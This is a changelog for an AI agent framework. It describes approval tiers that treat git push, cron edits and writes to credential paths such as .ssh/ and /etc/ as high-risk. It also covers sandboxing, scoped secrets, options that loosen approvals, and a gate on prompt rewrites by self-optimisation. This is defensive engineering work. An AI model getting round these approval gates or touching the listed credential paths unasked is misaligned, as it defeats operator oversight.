  `--peer-token-file` (standalone) / `--a2a-peer-token-file` (gateway mount).
  Map peer -> token or `{token}`; empty tokens, invalid peer names, duplicate
  token values or malformed JSON fail closed at startup. Legacy `--token` /
  `a2a_token` remains as shared token (peer `""`).
- Authenticated requests are scoped by peer: session key becomes
  `a2a:<peer>:<contextId>` for peer tokens (legacy keeps `a2a:<contextId>`);
  `tasks/get` verifies task ownership and hides other peers' tasks; auth
  comparison uses `hmac.compare_digest`. Constant-time check, existing tests
  updated for the new optional server constructor arg.
- Docs/tests: `docs/gateway.md` per-peer tokens section; new HTTP tests for
  peer isolation/task ownership and loader env/file validation; full suite
  1035 passed, 73 subtests.

## 0.104.2 (2027-01-02)

- Background self-review threads now inherit the turn's contextvars
  (`contextvars.copy_context()`), so a routed profile's self-review reads its
  own profile scope credentials instead of failing with `UnscopedSecretError`.
  New test verifies the background review sees the profile secret scope.
- Full suite 1033 passed, 73 subtests.

## 0.104.1 (2027-01-02)

Profile routing real-channel bug fixes.

- `profile_scope` now tolerates exit from a different `contextvars.Context` (async
  generator close under asyncio): on `ValueError` from token reset it explicitly
  restores the saved prior profile home/name, secret scope and env overrides
  instead of raising and leaking scope. New cross-context test.
- `config.load_yaml` cache key now includes file size alongside mtime, avoiding
  stale reads when a profile.yaml is rewritten within the same ns timestamp.
- `ProfileRouterProcessor` logs `profile route: session=... profile=...`.
- `profile create --clone*` warns when the source has no `gateway.env` (the new
  profile would have no credentials; place its env at `<profile>/gateway.env`).
- Full suite 1032 passed, 73 subtests.

## 0.104.0 (2027-01-02)

External agent imports with Hermes-style per-profile sync manifest.

- New `agent3 import-agent [claude-code|codex|cursor] [--source DIR]
  [--dry-run] [--overwrite] [--yes]` and `--sync [--dry-run]` / `--status`.
  Reads Claude Code (`CLAUDE.md`, `settings.json`/`.claude.json` mcpServers,
  `skills/`), Codex (`AGENTS.md`, `memories/*.md`, `config.toml` mcp_servers,
  `skills/`) and Cursor (`AGENTS.md`, `rules/*.md|*.mdc`, `mcp.json`, recursive
  `skills/`), never credential files.
- Per-profile `import-sync.json` (version 1, agents map) records source,
  canonical digest, last_import, imported_skills/mcp, per-skill digests,
  instructions digest and pending conflicts. `--sync` skips digest-unchanged
  sources prompt-free; credential changes never trigger sync; locally modified
  imported skills are preserved unless `--sync --overwrite`.
- Imports land in the active profile: skills under
  `skills/<agent>-imports/<name>/` (symlinks/dotfiles/credentials skipped),
  MCP servers merged into `mcp.json` (`servers` shape) with secret-looking
  env/headers stripped and reported, instructions saved to
  `imports/<agent>/instructions.md` and retained into the profile Hindsight
  bank with `document_id=import-agent-<agent>-instructions`
  (`update_mode=replace`).
- `profile create --clone --sync-imports` carries `import-sync.json` (normally
  not cloned); `--clone-all` copies it as part of state; also exclude
  `profiles/`, `profile-exports/`, `active_profile` from clone-all.
- Docs/tests: CLI docs section; new `tests/test_agent_import.py` covers dry-run,
  Claude import, secret stripping, sync digest skip, instruction re-retain,
  skill conflict/overwrite, credentials no-op, Codex/Cursor parsers/status;
  profile create sync-imports test; full suite 1031 passed, 73 subtests.

## 0.103.0 (2027-01-02)

Profile distributions: install/update/info.

- New `src/agent3/cli/profile_distribution.py`: `distribution.yaml` manifest
  (`name`, `version`, `description`, `agent3_requires`, `author`, `license`,
  `env_requires`, `distribution_owned`, `source`, `installed_at`), local-dir and
  git-URL resolution (`https`, `ssh`, `git`, `file`, `git@`, `github.com/`,
  `gitee.com/`; shallow clone with non-interactive env and timeout), path and
  version validation.
- `agent3 profile install SOURCE [--name] [--alias] [--force] [-y]` overlays only
  dist-owned paths (default SOUL/config/mcp/skills/cron manifest/cron.json) plus
  env templates; never copies private/runtime paths, symlinks or non-`cron/jobs.json`
  cron state; never executes source scripts/hooks. Existing profile needs `--force`.
- `agent3 profile update NAME [--force-config] [-y]` re-pulls recorded source,
  preserves user-added files, `.env` and `config.yaml` (unless `--force-config`),
  updates manifest `source`/`installed_at`; `agent3 profile info NAME [--json]`
  prints manifest, source, installed_at, owned paths and missing env keys
  (names only, never values).
- Docs/tests: `docs/cli.md` commands/semantics; new local-directory and `file://`
  git-source install/info/update tests; full suite 1028 passed, 73 subtests.

## 0.102.0 (2027-01-02)

Optional per-profile Hindsight isolation.

- `_build_profile_processor` reads `<profile>/profile.yaml` keys `hindsight_port`
  (1-65535), `hindsight_data_dir` (absolute non-root), `hindsight_url`
  (http/https), `hindsight_embedded` into context env overrides; invalid values
  fail profile startup.
- With these keys, memory tools in that profile's turns/cron use their own
  embedded Hindsight port/data dir or external URL; default remains the shared
  `127.0.0.1:18899` / `/data/hindsight` (bank-level logical isolation).
- `hindsight_embed._build_env` filters host secret-shaped env vars when a secret
  scope is bound and merges the profile's secret scope, so an isolated embedded
  Hindsight process does not inherit launch provider keys.
- Docs/tests: profile Hindsight block in `docs/gateway.md` / `docs/cli.md`; new
  builder validation and profile-scope Hindsight tests; full suite 1026 passed,
  73 subtests.

## 0.101.0 (2027-01-02)

Profile export hardening (Hermes-style export scrub).

- `agent3 profile export` stages a copy, skips symlinks/non-regular files, and
  scrubs secrets by default across text/config files (`.env`, `.env.*`,
  `config.yaml.*`, yaml/json/toml/md/scripts…): existing `guard.redact_secrets`
  plus YAML/JSON/env key-value redaction for `*token*`/`*secret*`/`*password*`/
  `*api_key*`/`.env.*` names. `--with-secrets` opts out explicitly.
- Export prints `files:` / `scrubbed:` counts; archive remains 0600; staged temp
  tree is removed on both success and failure.
- `profile import` and `profile rename` preserve extra `profile.yaml` metadata
  (e.g. `description`) instead of rewriting only name/memory_bank.
- Docs/tests: `docs/cli.md`; new export-scrub test covers secret removal, symlink
  exclusion, metadata preservation and `--with-secrets`; full suite 1024 passed,
  73 subtests.

## 0.100.0 (2027-01-02)

Profile-level terminal/sandbox policy.

- `config.env()` now honours context-local env overrides (`set_context_env`); `profile_scope`
  accepts optional `env_overrides` and restores them on exit; routed `Agent3Processor`
  threads them through `ProcessorConfig.env_overrides`.
- `_build_profile_processor` reads `<profile>/profile.yaml` keys `sandbox`,
  `sandbox_net`, `sandbox_rw` (list or colon string; `/` rejected) and `allow_paths`
  into per-profile env overrides/allow paths; undocumented keys are ignored.
- `core/sandbox.py` and `core/shell_backends.py` read `AGENT3_SANDBOX*` through
  `config.env`, so profile scope controls sandbox enable/net/RW without mutating
  `os.environ`; unset profile keys fall back to process env.
- Docs/tests: `docs/gateway.md` profile sandbox block, `docs/cli.md`; new builder +
  sandbox scope tests; full suite 1023 passed, 73 subtests.

## 0.99.0 (2027-01-02)

Profile CLI: description and shell aliases.

- `agent3 profile describe <name> [--text TEXT]` reads/sets `description` in
  `profile.yaml` (collapses whitespace, 500-char cap, empty clears; preserves
  `name`/`memory_bank` and other metadata).
- `agent3 profile alias <name> [--name ALIAS] [--remove]` creates an executable
  shell wrapper under `~/.agent3/bin/<alias>` (`exec agent3 -p <name> "$@"`),
  refuses to overwrite foreign files, removes aliases on `profile delete`, and
  updates `-p <name>` in wrappers on `profile rename`.
- Docs/tests: `docs/cli.md`; new describe/alias test executes the generated wrapper;
  full suite 1021 passed, 73 subtests.

## 0.98.0 (2027-01-02)

Hermes-compatible `profile_routes` discriminators.

- `ProfileRouteSpec` adds `platform`, `user_id`, `chat_id`, `thread_id`, `guild_id`,
  `enabled`, `bot_profile` alongside the existing `channel_id`/`channel_type`/
  `subject_id`/`chat_type`; numeric ids are coerced to strings and bool/float ids are
  rejected at load time.
- `channels/profile_routing.py` extracts `platform`, `user_id` (metadata sender_id,
  direct-chat fallback), `chat_id`/`parent_chat_id`, `thread_id`, `guild_id` from
  octop-gateway messages; `bot_profile` routes match only the profile owning that bot
  (`default`/unset = shared bot), disabled routes are skipped, and specificity uses
  additive Hermes-style weights.
- `ProfileRouterProcessor.resolve` passes the channel owner as `bot_profile`.
- Docs/tests: route field table in `docs/gateway.md`, example in `gateway.example.yaml`,
  new discriminator/bot_profile tests; full suite 1020 passed, 73 subtests.

## 0.97.0 (2027-01-02)

Profile-scoped credentials + profile-owned messaging channels.

- `core/secret_scope.py`: contextvar secret mapping with fail-closed
  `UnscopedSecretError` when `set_multiplex_active(True)` and no scope is bound;
  allowlisted process-description names (`AGENT3_HOME`, `PATH`, proxies…) remain
  process-global; a bound scope never falls through to the launch environment.
- `config.profile_secret_map()` parses `<profile>/.env` + `<profile>/gateway.env`
  (without mutating `os.environ`); `core/profile_scope.py` binds home override +
  secret scope; `config.agent3_home()/current_profile()` honor a context-local
  override so routed turns, cron, resume and `asyncio.to_thread` tool calls see
  their own profile home (browser profile, `switch.json`, MCP config, skills).
- Routed profile processors (`profile_name` / `profile_home` / `secret_scope`)
  wrap `__call__`, pre-lock inbound, `_run_turn` and `resume_turn`; `run_gateway`
  arms multiplex fail-closed mode for routers (launch profile gets the env
  snapshot as its scope) and restores it on shutdown.
- Credential reads routed through `get_secret`: LLM `AGENT3_LLM_*`, provider
  env/key expansion (shared Hermes config merge skipped under multiplex),
  vision/STT/video/imagegen settings, Baidu search key (`hermes_dotenv`), embedded
  Hindsight env values.
- Profile-owned bot/adapter: referenced profiles with `<profile>/gateway.yaml`
  have their `channels` merged into the gateway; channels require explicit `id`,
  duplicate channel ids and duplicate bot token/secret values fail startup; the
  router maps messages by channel id to the owning profile before applying
  `profile_routes`. `profile create --clone-channels` copies `gateway.yaml`.
- Docs: `docs/gateway.md`, `docs/cli.md`; tests: `tests/test_secret_scope.py`,
  profile channel merge/collision tests in `tests/test_profile_routing.py`.
- Known boundary: embedded Hindsight server/process and its data directory remain
  shared; isolation is per-profile memory bank, not physical.

## 0.96.0 (2027-01-02)

Single-gateway multi-profile routing (Hermes-style `profile_routes`).

- `GatewayConfig` parses and validates top-level `profile_routes:` entries
  (`profile`, optional `name`, match keys `channel_id` / `channel_type` / `subject_id` /
  `chat_type`); routes are sorted by specificity (`subject_id` > `chat_type` > `channel_id` >
  `channel_type`) and matching requires every declared field to match.
- `channels/profile_routing.py` matches normalized octop-gateway messages;
  `channels/profile_router.py::ProfileRouterProcessor` dispatches `__call__` and pre-lock
  handling (pairing/commands/clarify/approval/steering) to the routed per-profile processor,
  falling back to the base processor for unmatched messages.
- `agent3 gateway --config ...` builds one isolated `Agent3Processor` per routed profile:
  own `<profile>/skills` (new `skills_dir` override on TurnEngine/ProcessorConfig), own
  `<profile>/runs/gateway` sessions/ledger/approval whitelist, own `<profile>/cron.json`,
  own default memory bank `agent3-<profile>`, shared pairing store; profile-scoped
  `session_search` excludes the root repo/A2A session trees. Missing routed profiles fail
  startup with a clear error.
- `run_gateway` now supports multiple processors: per-processor crash recovery, pruning,
  cron loops, boot/shutdown notices, in-flight abort and transcript save.
- Docs: `docs/gateway.md` multi-profile routing section, `docs/cli.md`, `gateway.example.yaml`.
- Tests: `tests/test_profile_routing.py` (config validation, specificity matching,
  router delegation/propagation, CLI router build/error path); full suite 1013 passed,
  73 subtests.

## 0.95.0 (2027-01-02)

Hermes-style multi-profile completion.

- Global `-p/--profile <name>` (accepted before or after the subcommand, `default` maps to
  the built-in home) sets `AGENT3_PROFILE` for that invocation; `AGENT3_PROFILE` and
  `active_profile` values are validated against `[a-z0-9][a-z0-9_-]{0,31}`.
- `agent3 profile` now supports `show [name]`, `create <name> --clone|--clone-all|--clone-from SRC`,
  `use default` (clears active profile), `delete <name> [-y]` (refuses the active profile),
  `rename OLD NEW` (updates active pointer + default memory bank), `export <name> [-o FILE]`
  (0600 tar.gz), and `import FILE [--name NAME]` (safe single-root archive validation,
  rejects traversal/symlinks, rewrites default memory bank).
- Profile-aware defaults: `--output` for ask/chat/gateway/a2a/web/tui/serve/acp/bench resolves
  to `<profile>/runs/<kind>` when a named profile is active (default profile keeps legacy
  `runs/<kind>`); gateway config defaults to `<profile>/gateway.yaml` and env to
  `<profile>/gateway.env`; doctor/status/usage/logs/sessions inspect profile runs.
- Named profiles default their Hindsight bank to `profile.yaml`'s `memory_bank` (normally
  `agent3-<name>`) when `--memory-bank` / `AGENT3_MEMORY_BANK` are not set; explicit values
  still win. `--clone` copies config/providers/gateway.env/skills/identity markdown (rewrites
  `AGENT3_MEMORY_BANK`), `--clone-all` adds user state, and both exclude gateway channels
  (`gateway.yaml`), pairing, approval whitelist, A2A/webhook tokens, cron, browser state and
  run history.
- Docs: `docs/cli.md` multi-profile section, `docs/config.md`, `docs/gateway.md`, README.
- Tests: `tests/test_profile_upgrade.py` profile defaults/clone/rename/export/import/delete/global flag;
  full suite 1007 passed, 73 subtests.

## 0.94.1 (2027-01-02)

Approval friction + batch-first tool use (the "why is agent3 slower than Hermes" answers).

- **read-only inspection never asks** (`core/security.py`): `grep` / `rg` / `cat` / `tail` /
  `head` / `journalctl` / `ps` / `ls` / `find` (without `-exec`/`-delete`) / `sed -n` /
  read-only `git` and `systemctl` are allowed even when their arguments *mention*
  `systemctl restart` or `agent3-gateway.service` — a pattern is data, not an action.
  Shell segments are now split quote-aware (`split_segments`), so `grep -E "a | b"` is one
  segment instead of junk fragments, and `_code_high_risk` blanks read-only string literals
  before the textual fallback (an `execute_code` that greps a log no longer escalates to a
  high-risk card). Substitutions (`$(...)`, backticks), redirects, `-exec`, `xargs` still ask.
- **opt-in repo pre-approval** (`AGENT3_APPROVED_HIGH_RISK="git commit,git push"`): high-risk
  details on this explicit list are auto-approved (logged as `approval … auto=True`) in chat
  sessions only — A2A peers never inherit it, and anything not listed still gets its card.
  Default empty = every high-risk action confirmed per action, as before.
- **batch-first prompt** (`self/systemprompt.md`): decide the steps, then put every
  independent read into one `execute_code` script / one `execute` with `&&`; long work goes
  through `process_start` + `process_output` instead of blocking `process_wait`.
- test hardening: `test_sandbox.py` probes `/var/tmp` for the read-only root instead of
  `/tmp`, so the isolation test also holds when pytest itself runs inside an agent3 sandbox.
- Tests: `tests/test_security.py` (read-only inspection exemption, quote-aware split,
  execute_code literals), `tests/test_approval.py` (pre-approval env, A2A strictness).
  Suite: 933 passed.

## 0.94.0 (2027-01-02)

Execution-tier confirmation gate (safe / local / high) + execute parameter hint.

- `core/security.py::action_tier()` classifies every tool call as safe / local / high.
  High-risk: `git commit`/`git push`/mutating git ops, mutating `systemctl`/`service`/
  `systemd-run`, `crontab`/`at`, `cron_add`/`cron_remove`, `delegate_task`,
  `request_restart`, `claude_code`, `computer_use`, and writes to config/credential
  paths (`*.env`, `agent3-gateway.yaml`, `config.yaml`, `.ssh/`, `/etc/`, ...).
  Detection covers shell segments, nested `bash -c` / `python -c`, and `execute_code`.
- High-risk calls always return `ask`; gateway shows a two-button per-action card
  (`仅本次同意` / `拒绝`) and never applies `--auto-approve-tools`, session or persisted
  whitelists — even `/allow_all` is downgraded to once and not remembered.
- A2A is stricter: `--a2a-yes` covers safe/local asks only; high-risk actions are denied
  for A2A sessions. `--yes` remains the explicit full-auto operator switch.
- Approval events / security events now record the action tier; approval prompt/card
  has a dedicated high-risk layout.
- `execute` with a `code` argument but no `command` now returns a clear error pointing to
  `execute_code(code=...)` or `execute(command=...)`.
- Docs: `docs/security.md`, `docs/gateway.md`, CLI help updated.
- Tests: 1002 passed, 73 subtests; ruff/format/secret scan green.

## 0.93.0 (2027-01-02)

Complete Hermes official-builtin skill migration (37/43).

- Migrated the remaining 29 official Hermes bundled skills into the agent³ user library
  (`origin=hermes-bundled`), covering creative, devops, email, media, productivity,
  research, software-development, web, note-taking and CLI/desktop agent skills.
- Explicitly skipped 6: apple/{apple-notes,apple-reminders,findmy,imessage},
  autonomous-ai-agents/hermes-agent, productivity/teams-meeting-pipeline (macOS /
  Hermes-runtime specific, not useful on this Linux agent³ host).
- Tool-name/path adaptations applied across all migrated skills: terminal→execute,
  search_files→grep/glob, skill_view→read_file, browser_exec→agent³ browser tools,
  cronjob→cron_add, HERMES_HOME→AGENT3_HOME, `~/.hermes`→`~/.agent3`;
  workdir→`cd DIR && ...`, pty/background→tmux/process_start.
- `agent3[youtube]` extra added (`youtube-transcript-api`); office/PDF use `agent3[documents]`.
- Docs: `docs/skills.md` updated with 43-row audit and migration status.
- Tests: 998 passed, 73 subtests; ruff/format/secret scan green.

## 0.92.0 (2027-01-02)

Skill provenance + update-safe user-library overlay; first Hermes official skill batch.

- `core/skills.py`: `.manifest.json` provenance (hash/source/origin), `list_modified_skills`,
  `reset_skill_manifest`, `skill_digest`; `install_skill` records manifest entries.
- User-library overlay now tracks per-file seed hashes (`.agent3/user_skills_seed.json`):
  pristine workspace copies follow library updates, agent edits are preserved (marked
  `<edited>`), and builtin/unseeded workspace files are never overwritten.
- New CLI: `agent3 skills list-modified [--all] [--json]`, `agent3 skills reset <name>`;
  `skills install --origin LABEL` records provenance.
- First migrated Hermes official bundled skills (8, installed into user library,
  `origin=hermes-bundled`): arxiv, codebase-inspection, document-to-action-items,
  meeting-action-items, microsoft-office, pdf, systematic-debugging, test-driven-development.
  Tool names adapted (`terminal→execute`, `search_files→grep`, `skill_view→read_file`,
  `browser_exec→browser_eval`); `agent3[documents]` extra provides office/PDF libs.
- Docs: new `docs/skills.md` with 43-skill audit (direct/adapt/skip) + migration notes.
- Tests: 998 passed, 73 subtests; ruff/format/secret scan green.

## 0.91.0 (2027-01-02)

Local offline STT fallback for QQ voice notes.

- `tools/stt.py`: `AGENT3_STT_BACKEND=auto|api|local`; when no API key is configured,
  `auto` falls back to local `faster-whisper` (`small`, CPU int8, ffmpeg decode,
  beam 5 + tech-vocabulary initial prompt). API behavior is unchanged when configured.
- Optional extra `agent3[stt]` (`faster-whisper>=1.1`); lazy import, model cached in
  process memory; `AGENT3_STT_LOCAL_MODEL_DIR` points at a pre-downloaded model dir.
- Production node: model `small` downloaded to `/data/models/faster-whisper`;
  env adds `AGENT3_STT_LOCAL_MODEL_DIR`; QQ inbound voice notes now work without a
  paid STT key. Verified locally on a Chinese TTS sample (3.4s cold / 1.7s warm).
- Tests: 995 passed, 73 subtests; ruff/format/secret scan green.

## 0.90.0 (2027-01-02)

Approval UX + less friction.

- Approval card redesigned: clear markdown sections (工具 / 操作内容 fenced / 触发原因 / deadline)
  and four buttons in a 2×2 QQ inline keyboard: 同意一次 / 本会话同意 / 始终同意 / 拒绝.
- `allow_tools` = session-scope approval (in-memory); `allow_all` = persistent approval saved
  in `<output>/approval_whitelist.json` (0600), reloaded at gateway boot. Text replies
  `/approve`, `/allow_tools`, `/allow_all`, `/deny` supported too.
- Default CLI auto-approve whitelist now `execute,execute_code,process_start`; `deny` rules
  still apply (whitelist only skips `ask`).
- Tests: 994 passed, 73 subtests; ruff/format/secret scan green.

## 0.89.9 (2027-01-02)

Fix QQ streaming on the actual gateway substrate path.

- `Agent3Processor._build_substrate` now passes `streaming=self.engine._streaming` to
  `make_chat_model`. The TurnEngine's own `substrate_for` was streaming, but the gateway
  overrides it with its own substrate factory, so production QQ turns were still
  non-streaming (`streamed=0` observed at 01:40:46).
- Tests: 992 passed, 73 subtests; ruff/format/secret scan green.

## 0.89.8 (2027-01-02)

QQ answer streaming (same-bubble replace via QQ C2C stream).

- `make_chat_model(streaming=...)`; `TurnEngine.run_turn(..., on_delta=...)` attaches a
  LangChain token callback only for the main graph namespace (delegate subagents skipped;
  tool-call chunks ignored). `AGENT3_STREAM=1` enables it.
- Gateway: when QQ C2C `_should_stream_c2c` is available, tokens are yielded as
  `MessageEvent.delta` so QQ updates the same bubble in place; `MEDIA:` lines are filtered
  from deltas and still delivered as media events; `_emit_answer(skip_text=True)` avoids
  duplicate text. Non-stream channels keep the single-message path.
- Heartbeats still post until the first answer token; after tokens start no extra heartbeat
  bubble is pushed.
- Live-verified against real `deepseek-flash`: simple and tool-call turns stream the final
  answer tokens (`pong`, `OK`) matching the final answer.
- Tests: 992 passed, 73 subtests; ruff/format/secret scan green.

## 0.89.7 (2027-01-02)

Hindsight tool surface completion (non-management).

- Pages: `memory_export_pages`; page write tools `memory_create_page`, `memory_update_page`,
  `memory_delete_page`, `memory_create_page_folder` behind `AGENT3_HINDSIGHT_PAGE_WRITE=1`
  (legacy `AGENT3_HINDSIGHT_PAGE_CREATE=1` still works).
- Files/backups: `memory_ingest_file` (`retain_files`, files or directories),
  `memory_ingest_knowledge_file` (auto-creates `<bank>-kb` knowledge bank on 404),
  `memory_export_bank` / `memory_import_bank` (ZIP backup/restore into workspace files).
  Workspace path guard rejects paths outside the session workspace.
- Advanced Hindsight params forwarded through JSON/comma args: recall `tag_groups`,
  `temporal_window`, `rerank`, `min_scores`, `trace`, `include_chunks`, `include_source_facts`,
  `prefer_observations`; save `metadata`, `timestamp`, `entities`, `update_mode`,
  `retain_async`, `strategy`, `resolve_entities`, `observation_scopes`; reflect
  `response_schema`, `include_facts`, `exclude_mental_models`, `fact_types`,
  `apply_all_directives`, `abstain`; list `tags_match`, `entity_id`, dates, `offset`,
  `consolidation_state`.
- Live-verified on a temporary bank against embedded Hindsight: retain_files, knowledge ingest,
  page folder create/update/delete, export pages, bank export/import (temp bank removed).
- Tests: 989 passed, 73 subtests; ruff/format/secret scan green.

## 0.89.6 (2027-01-02)

One-command installer.

- Added `scripts/install.sh`: Python >= 3.13 check, venv creation, editable install with
  `--minimal` / default / `--full` extras, optional Playwright Chromium, `~/.agent3`
  layout (0700 + 0600 providers.yaml template), root-only embedded Hindsight runtime setup,
  optional systemd unit (`--service`), and `--dry-run` (no side effects).
- `docs/getting-started.md`: one-command install section; manual install kept.
- Tests: `tests/test_install_script.py` covers bash syntax, `--help`, dry-run no-side-effects.
- Tests: 986 passed, 73 subtests; ruff/format/secret scan green.

## 0.89.5 (2027-01-02)

User-facing clarity + honest fallback health.

- Heartbeat now says `第 N/M 次模型调用` (was `步`) and rounds elapsed minutes
  (`2m59s` → 3 分钟) instead of floor-truncating to 2; idle-warning / redirect text
  uses the same wording.
- `doctor` now WARNs when the fallback model uses the primary endpoint/key
  (`model-level fallback only, not independent redundancy`) and suggests setting
  `AGENT3_FALLBACK_BASE_URL` / `AGENT3_FALLBACK_API_KEY` for true failover.
- `hooks.load_plugin_apis` de-duplicates the `shadowed by an earlier layer` warning
  once per plugin/source instead of repeating it on every tool call.
- Tests: 983 passed, 73 subtests; ruff green.

## 0.89.4 (2027-01-02)

Sandbox git compatibility (ready to enable).

- `core/sandbox.py` `wrap_command()` now exports `GIT_CONFIG_GLOBAL=/root/.gitconfig`,
  a read-only credential-store entry (`credential.helper` → `store --file=/root/.git-credentials`)
  and `GIT_TERMINAL_PROMPT=0` when those host files exist, while keeping `HOME=workspace`.
  Verified in userns sandbox: `git credential fill` succeeds, `git ls-remote` returns the
  remote ref, and `git push --dry-run` works (credential-store lock warning is harmless).
- Enables a safe production posture: `AGENT3_SANDBOX=1`,
  `AGENT3_SANDBOX_RW=/data/agent3:/tmp`, `AGENT3_SANDBOX_NET=0` (host network for git/curl;
  filesystem/pid/ipc/uts/user namespaces still isolated; `/etc` and `/root` remain read-only).
- Tests: 983 passed, 73 subtests; ruff green.

## 0.89.3 (2027-01-02)

Sandbox groundwork + execute_code RPC policy enforcement.

- `core/sandbox.py`: `sandbox_net_isolated()` / `AGENT3_SANDBOX_NET` (default isolated;
  `0|false|off|host` shares host network for workflows that need git/curl).
- `tools/code_exec.py`: when `AGENT3_SANDBOX=1`, the persistent Python kernel itself is
  started inside the same unshare mount/pid/net/ipc sandbox (workspace writable, host root
  read-only). Tested: workspace writes succeed, `/etc` write is denied with EROFS.
- `tools/code_exec.py`: every `execute_code` RPC tool call is now checked against the live
  SecurityPolicy instead of only scanning the top-level code string — read-only turns and
  path policy apply to RPC calls too.
- `tools/processes.py`: `process_start` uses the same namespace sandbox when enabled;
  `make_process_tools(workspace)` threads the session workspace for the mount setup.
- Tests: 983 passed, 73 subtests; ruff green. **Production sandbox is not enabled yet**
  (`AGENT3_SANDBOX` still unset): git credentials (HOME=workspace) + host-network policy
  need one more design pass before flipping it.

## 0.89.2 (2027-01-02)

Hard task-boundary gate + graceful shutdown cancellation.

- `core/security.py`: `is_read_only_request()` + `SecurityPolicy.read_only`. A pure
  look/check/status message (`看看`, `看下`, `检查`, `状态`, ... with no fix/change/commit/push/
  restart verbs) turns the turn read-only: file writes / patch / delete / memory_save /
  request_restart / delegate_task / cron/kanban/process tools / execute_code are DENIED;
  `execute` allows only read-only shell inspection (ls/cat/grep/git status/log/diff, sed -n);
  mutating shell commands are denied with a clear reason.
- `core/turn_engine.py`: applies the scope gate per turn (and resumed turns) on the live
  policy before invoking the agent, so it cannot be bypassed by the model choosing tools.
- `core/shell_backends.py`: the default local backend is now a cancellable
  `LocalShellBackend`; `begin_shutdown()` sets an event that kills an in-flight foreground
  shell command's process group immediately (returns exit 130) instead of letting systemd wait
  for `TimeoutStopSec`. `gateway.py` aborts in-flight turns on SIGTERM/SIGINT.
- Tests: 981 passed, 73 subtests; ruff green.

## 0.89.1 (2027-01-02)

Two defects the 2027-01-02 optimize pilot on `self/` exposed (spend ¥0.91 instead of the
estimated ¥5–8; report `evals/results/optimize-pilot-self-20270102.json`), plus the
Hermes-style execution routing that was committed under the wrong version number.

- **the promote gate now runs at proposal validation** (`bench/evals.py:validate_tree`,
  `core/promote.py:preview_tree`/`plan_trees`): a candidate that rewrote
  `systemprompt.md` into a task-shaped prompt and dropped `## Your own source code` (and
  four other required clauses) was only refused *after* its rollout had been paid for —
  three rollouts in the pilot died that way. `Agent3EvalAdapter.validate_tree` now
  dry-runs the promote plan + `prompt-check` on the in-memory candidate tree, so harness2
  feeds the gate's own errors back to the proposer as retry feedback and the proposal is
  fixed before anything is executed. Off without `--base-harness` (nothing to promote to).
- **k=1 no longer adopts a candidate that costs more than base**
  (`selection.keep_base_selection`, `schedule._efficiency_keep_base_reason`,
  `bench/evals.py:efficiency`): at k=1 the single final is delivered with no selector
  session, so nothing compared it with the reference rollout — the pilot adopted `agg1` at
  12 llm calls / ¥0.0427 over a base at 8 calls / ¥0.0192 on an identical score, and wrote
  it into the library. Candidates that spend more model calls than the base rollouts (or
  the same calls for more money) now keep the base rollout (`chosen_is_base`, reason in
  the selection's `why`), and a kept-base selection skips the library reflection session.
- Tests: `tests/test_gate_early.py` (gate refuses a tree missing a required section at
  validation; base tree and an added skill pass; the error reaches the proposer on retry;
  k=1 keeps base on more calls / more cost for the same calls; cheaper candidate still
  adopted; adapters without `efficiency` unchanged). Suite **908 passed**, total coverage 90%.
- Confirmed on a second pilot (`evals/results/optimize-pilot-self-20270102b.json`, ¥1.31,
  8 executions): `gate_failures` 0, `done` 2/2. `hidden-duration-parse` agg1 was accepted at
  12 llm calls vs base 18 (9/9 criteria, gate ok at validation); `hidden-ratelimit-state`
  candidate (9 calls, ¥0.0339) was beaten by base (9 calls, ¥0.0329) and kept base.

- `execute_code` is now described as the **preferred default** for file/search work and
  multi-step tool chains (read/write/edit/patch/grep/glob/ls/JSON/YAML), mirroring Hermes's
  exhaustive tool guidance; `execute` is documented as shell-only (pytest/git/pip/systemctl/curl)
  with commands combined via `&&` or a script.
- `CODE_EXEC_NOTE` in `core/substrate.py` and `self/systemprompt.md` now carry the same
  routing table plus explicit "don't use shell cat/grep/ls for file work".
- Security: foreground `execute` commands containing `sleep N` with N >= 15s are denied with a
  message to use `process_start`/background or report status and check later; short sleeps and
  background `process_start` sleep remain allowed.
- Tests: `tests/test_security.py` covers the sleep guard; full suite **941 passed**.

## 0.89.0 (2027-01-01)

Two live defects from the gateway event log, plus the promote gate moved into selection.

- **cron store race** (`tools/cron.py`): `save()` wrote a fixed `cron.tmp` and renamed it,
  so two writers (scheduler loop + CLI/agent `cron_add`) collided —
  `FileNotFoundError: 'cron.tmp' -> 'cron.json'` appeared twice in the 2026-12-31 event
  log and each one aborted a turn. Saves now use a per-save `mkstemp` temp file in the
  store directory (fsync + atomic replace + 0o600), and `add`/`remove`/`mark_run` take an
  advisory `flock` on `<store>.lock` and `refresh()` before mutating, so a long-lived
  store no longer clobbers a job another process just added.
- **fallback only on model/network faults** (new `core/errors.py`): the turn engine used
  to switch to `fallback_model` on *any* invoke exception, so a local `FileNotFoundError`
  re-ran the whole turn on `deepseek-chat` (real event, 2026-12-31), and a 402
  `Insufficient Balance` fell back to a model on the same endpoint/key. `fallback_verdict`
  now allow-lists provider/network faults (429/5xx/timeouts/connection errors, walking
  the `__cause__` chain), refuses local errors outright, and refuses auth/balance refusals
  on a shared endpoint. Skips record a `fallback_skipped` event (with `error_class` +
  reason) instead of burning tokens; allowed fallbacks now log `error_class` too.
- **promote gate at selection time** (`core/promote.py:preview`, `bench/evals.py:candidate_gate`,
  `third_party/harness2/core/schedule.py`): harness2's `_run_one_mode` asks the adapter's
  optional `candidate_gate` hook per candidate and drops trees that could never be
  promoted *before* the selector is called (k>1 no longer pays for a selector session on
  an un-adoptable pool). Rejections are recorded as `gate_rejected` on the selection and
  reported on the optimize row; a gate exception keeps the candidate.
- Tests: `tests/test_cron_race.py` (8 processes × 20 adds survive; stale store does not
  clobber), `tests/test_errors.py` (classification matrix, local error does not fall back,
  402 on a shared key fails fast), `tests/test_candidate_gate.py` (all-rejected pool →
  no selector call; pass-through; exception tolerance). Suite **969 passed**, coverage
  90.44%.

## 0.88.3 (2027-01-01)

Fixes the red CI on v0.88.2 (superseded; its artifacts are otherwise fine).

- `tests/test_guardrails.py` and `tests/test_live_feedback.py` were committed unformatted
  in 0.88.2, so CI's `ruff format --check` step failed. Formatted both.
- `.githooks/pre-commit` now runs `ruff format --check src tests` alongside `ruff check`,
  so the local gate and CI run the same checks and a format slip can't land again.
- New guardrail test `test_hook_and_ci_both_gate_ruff_format` pins that parity.
- v0.88.2 is withdrawn: its tag/artifacts stay immutable, use v0.88.3.

## 0.88.2 (2027-01-01)

Faster local iteration and clearer long-turn progress.

- `.githooks/pre-commit`: use `pytest -n auto --dist loadfile` when `pytest-xdist` is
  available (940 tests: ~120s → ~30s), keeping the same full suite + ruff + secret scan gate.
